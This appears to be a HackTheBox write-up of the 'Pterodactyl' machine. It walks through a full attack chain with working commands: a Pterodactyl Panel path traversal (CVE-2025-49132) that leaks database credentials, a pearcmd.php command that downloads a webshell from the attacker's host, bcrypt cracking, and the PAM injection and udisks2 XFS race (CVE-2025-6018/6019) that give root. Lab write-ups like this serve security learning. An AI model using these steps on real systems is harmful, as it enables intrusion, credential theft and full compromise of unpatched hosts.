---
tags:
  - CTF
  - HackTheBox
  - writeup
  - pearcmd
  - path-traversal
  - pterodactyl-panel
  - laravel
  - php-fpm
  - bcrypt
  - keyboard-walk
  - pam-injection
  - udisks2
  - xfs
  - polkit
  - CVE-2025-49132
  - CVE-2025-6018
  - CVE-2025-6019
  - dbus
  - btrfs
  - suid
difficulty: Medium
platform: HackTheBox
date: 2026-04-05
status: Pwned ✅
flags:
  user: ae917cf37400ac98817d124acf84aca8
  root: c99d80c48a7dc05821ac85113074796d
---

# Pterodactyl — HackTheBox

---

## Summary

Pterodactyl is a medium-rated Linux machine running openSUSE with a Pterodactyl Panel game server management interface. Initial access comes through CVE-2025-49132, a locale path traversal that leaks the Laravel `.env` file containing database credentials and the APP_KEY. RCE is achieved via PHP PEAR command injection through `pearcmd.php`, exploiting `register_argc_argv=On` and `cgi.fix_pathinfo=On` to write a webshell. Database enumeration reveals bcrypt hashes for two panel users; cracking the keyboard-walk password `!QAZ2wsx` provides SSH access as phileasfogg3 and the user flag. Privilege escalation chains two 2025 CVEs: CVE-2025-6018 (PAM environment variable injection via `~/.pam_environment` to gain polkit `allow_active` privileges) and CVE-2025-6019 (udisks2/libblockdev XFS resize race condition that temporarily mounts a SUID-root image without `nosuid`).

---

## Flags

| Flag | Value |
|------|-------|
| User flag | `ae917cf37400ac98817d124acf84aca8` |
| Root flag | `c99d80c48a7dc05821ac85113074796d` |

---

## Enumeration

```bash
echo "<IP> pterodactyl.htb panel.pterodactyl.htb play.pterodactyl.htb" | sudo tee -a /etc/hosts
```

```bash
nmap -p- -sV -sC <IP>
# Open ports:
# 22/tcp - OpenSSH (key-only auth)
# 80/tcp - nginx 1.21.5 → pterodactyl.htb
```

Port 80 redirected to `pterodactyl.htb`. PHP 8.4.8 via FPM/FastCGI on SUSE Linux. A `phpinfo.php` page confirmed `disable_functions` was empty, `cgi.fix_pathinfo=On`, and `register_argc_argv=On`. The changelog revealed Pterodactyl Panel v1.11.10 with PHP-PEAR installed.

VHOST enumeration discovered `panel.pterodactyl.htb` (Pterodactyl Panel login page) and `play.pterodactyl.htb` (redirect to main site).

---

## Step 1 — CVE-2025-49132: Locale Path Traversal for Config Leak

Searchsploit returned exploit 52341.py for Pterodactyl Panel v1.11.10, exploiting path traversal in the locale loading endpoint to read arbitrary JSON-compatible files.

```bash
# Leak the .env database configuration
curl -s 'http://panel.pterodactyl.htb/locales/locale.json?locale=../../../pterodactyl&namespace=config/DATABASE_NAME'
```

This leaked the full Laravel `.env` contents including:

| Parameter | Value |
|-----------|-------|
| DB_HOST | 127.0.0.1:3306 |
| DB_DATABASE | panel |
| DB_USERNAME | pterodactyl |
| DB_PASSWORD | PteraPanel |
| APP_KEY | base64:UaThTPQnUjrrK61o+Luk7P9o4hM+gl4UiMJqcbTSThY= |
| HASHIDS_SALT | pKkOnx0IzJvaUXKWt2PK |
| SESSION_DRIVER | redis |

> [!tip] **Locale Traversal Pattern**
> The locale endpoint normalizes paths but doesn't sanitize `../` sequences. Combined with a `namespace` parameter that maps to directory structures, this allows reading any file that PHP can parse as a key-value config. The `.env` file through Laravel's config caching is a prime target.

---

## Step 2 — RCE via PEAR Command Injection

PHP-PEAR's `pearcmd.php` was present at `/usr/share/php/PEAR/pearcmd.php` (confirmed by 500 error vs `[]` for missing files). With `register_argc_argv=On`, query string parameters are passed as CLI arguments to PEAR commands when included via the locale traversal.

```bash
# Host a webshell on Kali
echo '<?php system($_GET["c"]); ?>' > /tmp/shell.php
cd /tmp && python3 -m http.server 8888 &

# Use pearcmd install to download shell to a writable location
curl -s 'http://panel.pterodactyl.htb/locales/locale.json?locale=../../../../../usr/share/php/PEAR&namespace=pearcmd&+install+-R+/tmp+http://<YOUR_IP>:8888/shell.php'
```

The shell landed at `/tmp/tmp/pear/download/shell.php` and was accessible via the locale traversal:

```bash
# Execute commands via webshell
curl -s 'http://panel.pterodactyl.htb/locales/locale.json?locale=../../../../../tmp/tmp/pear/download&namespace=shell&c=id'
# uid=474(wwwrun) gid=477(www)
```

> [!warning] **PEAR Install Writes to Nested Paths**
> The `-R /tmp` flag sets the install root, but PEAR creates `tmp/pear/download/` underneath it, resulting in `/tmp/tmp/pear/download/shell.php`. This nested path is easy to miss when trying to locate the uploaded file.

---

## Step 3 — Database Enumeration and Hash Cracking

MySQL CLI was denied for the `pterodactyl` user connecting from `localhost`, but worked through PHP's PDO connecting to `127.0.0.1`. A PHP script dumped the users table:

```bash
cat > /tmp/dbdump.php << 'EOF'
<?php
$pdo = new PDO('mysql:host=127.0.0.1;dbname=panel', 'pterodactyl', 'PteraPanel');
$stmt = $pdo->query("SELECT id, username, email, password, root_admin FROM users");
while ($row = $stmt->fetch(PDO::FETCH_ASSOC)) {
    echo implode(' | ', $row) . "\n";
}
?>
EOF
php /tmp/dbdump.php
```

| User | Email | Hash | Admin |
|------|-------|------|-------|
| headmonitor | headmonitor@pterodactyl.htb | `$2y$10$3WJht3...` | 1 |
| phileasfogg3 | phileasfogg3@pterodactyl.htb | `$2y$10$PwO0TB...` | 0 |

```bash
# On Kali with RTX 4090
hashcat -m 3200 hashes.txt /usr/share/wordlists/rockyou.txt
# $2y$10$PwO0TBZA8hLB6nuSsxRqoO...:!QAZ2wsx
```

The password `!QAZ2wsx` is a keyboard walk pattern (Shift+1, then diagonal down-right on QWERTY). The headmonitor hash did not crack with rockyou or targeted keyboard walk lists.

> [!note] **MySQL localhost vs 127.0.0.1**
> MySQL treats `localhost` and `127.0.0.1` as different hosts. The `pterodactyl` user was granted access from `127.0.0.1` only, so CLI tools connecting via the socket (which resolves as `localhost`) were rejected, while PDO specifying the IP address succeeded.

---

## Step 4 — SSH as phileasfogg3 (User Flag)

```bash
su - phileasfogg3
# Password: !QAZ2wsx
```

Lateral movement from wwwrun to phileasfogg3 worked via `su`. SSH with the same password also worked.

```bash
cat /home/phileasfogg3/user.txt
# ae917cf37400ac98817d124acf84aca8
```

Post-exploitation revealed a critical sudo configuration:

```bash
sudo -l
# (ALL) ALL
# Defaults targetpw
```

The `targetpw` flag means sudo asks for the TARGET user's password, not the invoking user's password. Running `sudo -u root` requires root's password (unknown). Running `sudo -u phileasfogg3` requires phileasfogg3's password (known), but that only executes commands as the same user.

An email from headmonitor warned about "unusual udisksd activity", pointing to the privilege escalation vector.

> [!important] **targetpw Changes sudo's Authentication Model**
> With `targetpw`, `sudo -u root command` asks for root's password. This makes the (ALL) ALL rule useless for direct root escalation without knowing root's password. The intended path is through udisks2 and polkit instead.

---

## Step 5 — CVE-2025-6018: PAM Environment Injection for Polkit allow_active

The udisks2 polkit policy allowed `loop-setup` and `filesystem-mount` for `allow_active` sessions (physical console users), but SSH sessions lacked a seat assignment and were treated as inactive.

```bash
loginctl session-status
# State: active (but no Seat assigned)
```

Polkit `allow_active: yes` requires both `Active=yes` AND a seat assignment. openSUSE's PAM configuration calls `pam_env.so` with `user_readenv=1` before `pam_systemd.so`, allowing environment variable injection via `~/.pam_environment`:

```bash
cat > ~/.pam_environment << 'EOF'
XDG_SEAT OVERRIDE=seat0
XDG_VTNR OVERRIDE=1
XDG_SESSION_TYPE OVERRIDE=x11
XDG_SESSION_CLASS OVERRIDE=user
XDG_RUNTIME_DIR OVERRIDE=/tmp/runtime
EOF

mkdir -p /tmp/runtime
exit
```

After reconnecting via SSH:

```bash
ssh phileasfogg3@pterodactyl.htb

loginctl show-session $(loginctl list-sessions --no-legend | awk '{print $1}' | head -1) -p Seat -p Active -p State
# Seat=seat0
# Active=yes
# State=active

udisksctl loop-setup -f /tmp/test.img --no-user-interaction
# Now succeeds instead of "NotAuthorizedCanObtain"
```

> [!tip] **PAM Module Ordering is Everything**
> The vulnerability exists because `pam_env.so` (which reads `~/.pam_environment`) runs before `pam_systemd.so` (which registers the session with logind). By injecting `XDG_SEAT=seat0` and `XDG_VTNR=1`, the SSH session is registered as a local console session. Debian/Ubuntu are not vulnerable because their PAM ordering calls `pam_env.so` after `pam_systemd.so`.

---

## Step 6 — CVE-2025-6019: udisks2 XFS Resize Race Condition (Root)

With `allow_active` privileges, the attack exploits a flaw in libblockdev's XFS resize handler. When udisks2 resizes an XFS filesystem that isn't currently mounted, libblockdev temporarily mounts it at `/tmp/blockdev.XXXXXX` WITHOUT the `nosuid` flag. A SUID-root bash inside the XFS image becomes executable during this window.

**Image preparation (on Kali):**

```bash
# Get target's bash binary for library compatibility
scp phileasfogg3@pterodactyl.htb:/bin/bash /tmp/victim_bash

# Create XFS image with compatible flags
dd if=/dev/zero of=/tmp/xfs.img bs=1M count=300
mkfs.xfs -f -m rmapbt=0,reflink=0 -i exchange=0 -n parent=0 /tmp/xfs.img

# Mount and embed SUID bash
sudo losetup /dev/loop10 /tmp/xfs.img
sudo mount -t xfs /dev/loop10 /mnt
sudo cp /tmp/victim_bash /mnt/bash
sudo chown root:root /mnt/bash
sudo chmod 04555 /mnt/bash  # -r-sr-xr-x
sync
sudo umount /mnt
sudo losetup -d /dev/loop10

# Transfer with integrity preservation
base64 /tmp/xfs.img > /tmp/xfs.b64
scp /tmp/xfs.b64 phileasfogg3@pterodactyl.htb:/tmp/xfs.b64
```

**Exploitation (on target):**

```bash
# Decode and verify integrity
base64 -d /tmp/xfs.b64 > /tmp/xfs.img

# Clean environment
rm -rf /tmp/blockdev.* 2>/dev/null
killall -KILL gvfs-udisks2-volume-monitor 2>/dev/null

# Set up loop device (DO NOT mount)
LOOPDEV=$(udisksctl loop-setup --file /tmp/xfs.img --no-user-interaction 2>&1 | grep -o '/dev/loop[0-9]*')
LOOPNAME=$(basename $LOOPDEV)

# Start watcher - catches the temp mount and holds it open
while true; do /tmp/blockdev*/bash -c 'sleep 10; ls -l /tmp/blockdev*/bash' && break; done 2>/dev/null &

# Trigger resize - libblockdev mounts at /tmp/blockdev.XXXXXX without nosuid
gdbus call --system --dest org.freedesktop.UDisks2 \
  --object-path /org/freedesktop/UDisks2/block_devices/$LOOPNAME \
  --method org.freedesktop.UDisks2.Filesystem.Resize 0 '{}'
# Error: target is busy (watcher is holding the mount open)
# -r-sr-xr-x 1 root root 1012656 /tmp/blockdev.XXXXXX/bash

# Execute SUID bash
/tmp/blockdev*/bash -p
id
# uid=1002(phileasfogg3) gid=100(users) euid=0(root)
cat /root/root.txt
```

> [!warning] **XFS Version Compatibility is Critical**
> Kali's newer xfsprogs creates V5 XFS with features like `exchange=1`, `parent=1`, `rmapbt=1` that older kernels can't read. Use `-m rmapbt=0,reflink=0 -i exchange=0 -n parent=0` for compatibility. Using V4 (`crc=0`) also fails on newer kernels that dropped V4 support. Always test mount on the target before attempting the exploit.

> [!warning] **Use the Target's Bash Binary**
> A bash binary from Kali or another distro will fail on the target due to glibc/shared library mismatches, even on the same x86_64 architecture. Always `scp` the target's `/bin/bash` and embed that in the XFS image.

> [!important] **Clean /tmp/blockdev.* Before Each Attempt**
> Stale `blockdev.*` directories from failed resize attempts accumulate in `/tmp`. The glob `/tmp/blockdev*/bash` iterates through all of them, making the watcher too slow to catch the race. Always `rm -rf /tmp/blockdev.*` before retrying.

---

## Attack Chain Summary

```
Port 80 → nginx → pterodactyl.htb
→ VHOST enumeration → panel.pterodactyl.htb (Pterodactyl Panel v1.11.10)
→ CVE-2025-49132: locale path traversal → .env leak (DB creds, APP_KEY)
→ pearcmd.php + register_argc_argv → install webshell to /tmp
→ Locale traversal includes webshell → RCE as wwwrun
→ PHP PDO → MariaDB dump → bcrypt hashes
→ hashcat -m 3200 → phileasfogg3:!QAZ2wsx (keyboard walk)
→ su/SSH as phileasfogg3 → user flag
→ CVE-2025-6018: ~/.pam_environment → XDG_SEAT=seat0 → polkit allow_active
→ CVE-2025-6019: XFS image with SUID bash → udisksctl loop-setup
    → Filesystem.Resize via D-Bus → libblockdev mounts at /tmp/blockdev.* without nosuid
    → Watcher catches temp mount → execute SUID bash → euid=0(root)
    → root flag
```

---

## Key Concepts

**PHP PEAR Command Injection via register_argc_argv**
When PHP's `register_argc_argv` is enabled and `cgi.fix_pathinfo` is on, query string parameters from a web request are parsed as CLI arguments (`$argv`). If an attacker can include `pearcmd.php` (present in most PHP-PEAR installations), they can execute arbitrary PEAR commands like `install` to download and write files to the server. This is a well-known technique that bypasses `disable_functions` because PEAR commands execute through PHP's own functionality, not through `system()` or `exec()`.

**PAM Module Ordering and Environment Injection (CVE-2025-6018)**
Linux-PAM's `pam_env.so` module reads `~/.pam_environment` to set environment variables for the user's session. On openSUSE/SLES 15, this module runs before `pam_systemd.so` in the PAM stack. Since `pam_systemd.so` uses `pam_getenv()` to read `XDG_SEAT` and `XDG_VTNR` when registering the session with systemd-logind, an attacker can inject these values to fake physical console presence. This grants polkit `allow_active` privileges, unlocking actions normally reserved for users sitting at the physical machine. The fix is to set `user_readenv=0` in pam_env configuration, which has been the default since Linux-PAM 1.4.0.

**udisks2/libblockdev XFS Resize nosuid Gap (CVE-2025-6019)**
When udisks2 receives a `Filesystem.Resize` request for an XFS filesystem that isn't currently mounted, it delegates to libblockdev, which temporarily mounts the filesystem at `/tmp/blockdev.XXXXXX` to run `xfs_growfs`. This temporary mount is created without the `nosuid` and `nodev` security flags that udisks2 normally applies for user-initiated mounts. An attacker who can trigger this resize (requires `allow_active` polkit privileges) can plant a SUID-root binary in their XFS image and execute it during the brief window when the filesystem is mounted without nosuid. The watcher loop technique holds the mount open by keeping a process running from the mounted filesystem, preventing the cleanup from completing.

**Keyboard Walk Password Patterns**
The password `!QAZ2wsx` follows a keyboard walk pattern: Shift+1 (`!`), then the column of keys directly below it on QWERTY (`Q`, `A`, `Z`), then the next column starting from `2` (`w`, `s`, `x`). These patterns appear random but are highly predictable. Hashcat's rule-based attacks and specialized keyboard walk generators can crack them efficiently. When one user's password is a keyboard walk, always test similar patterns against other hashes on the same system.

**XFS Version Compatibility Across Kernels**
XFS has two on-disk format versions: V4 (`crc=0`, pre-2014) and V5 (`crc=1`, default since xfsprogs 5.x). Newer kernels (6.x+) dropped V4 support entirely, while older kernels may not support all V5 features like `exchange`, `parent`, or `rmapbt`. When building XFS images for cross-system exploits, explicitly set compatible feature flags and always verify the image mounts on the target before attempting the exploit.

---

## Dead Ends

| Approach | Why It Failed |
|----------|--------------|
| CVE-2021-3560 polkit timing bypass | polkit v121 is patched against this race condition |
| Cracking headmonitor bcrypt hash | Not in rockyou, not a keyboard walk, no other wordlist matched |
| MySQL FILE privilege (LOAD_FILE) | pterodactyl user has USAGE only, no FILE privilege |
| Laravel XSRF token deserialization | Modern Laravel doesn't deserialize session tokens |
| Direct `sudo -u root` | targetpw requires root's password which is unknown |
| Mounting /dev/sda1 with subvolid=5 | Already mounted error, can't remount with different options |
| Writing to /etc (password changes) | BTRFS subvolume mounted read-only |
| Root cron job exploitation | No root cron jobs detected during monitoring |

---

## Tools

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning, service enumeration |
| `ffuf` | VHOST discovery |
| `searchsploit` | Finding CVE-2025-49132 exploit |
| `curl` | Locale traversal, webshell interaction, PEAR exploitation |
| `hashcat` | bcrypt hash cracking (mode 3200) |
| `udisksctl` | Loop device setup, filesystem mount/unmount |
| `gdbus` | D-Bus method calls for Filesystem.Resize |
| `loginctl` | Session and seat verification |
| `mkfs.xfs` | XFS filesystem creation with compatible flags |
| `base64` | Integrity-preserving file transfer |
| `php` | Database interaction via PDO |

---

## Lessons Learned

1. **PAM module ordering creates subtle privilege boundaries.** The difference between "pam_env before pam_systemd" and "pam_env after pam_systemd" is the difference between a full root chain and no vulnerability at all. Understanding how PAM stacks work across distributions is essential for both offensive and defensive security.

2. **XFS image compatibility requires explicit flag management.** Building an XFS image on one system and using it on another can fail silently due to feature flags. Always test the image mounts on the target before investing time in the exploit. Use minimal feature flags (`rmapbt=0,reflink=0`) for maximum compatibility.

3. **Always use the target's binaries for SUID exploits.** Dynamic linking means a bash binary from Kali will crash on SUSE due to glibc version mismatches. SCP the target's `/bin/bash` before building the exploit image. This applies to any dynamically linked binary used in a SUID context.

4. **Transfer binary files with integrity checks.** SCP can corrupt large binary files, especially over unstable VPN connections. Using base64 encoding with MD5 verification on both ends ensures the exploit image arrives intact. A single flipped bit can make an XFS superblock unreadable.

5. **Clean up race condition artifacts between attempts.** Stale `blockdev.*` directories from failed resize calls slow down the glob-based watcher loop, causing it to miss the race window. Always clean `/tmp/blockdev.*` and delete unused loop devices before each exploit attempt.

---

*HackTheBox — Pterodactyl | Pwned*
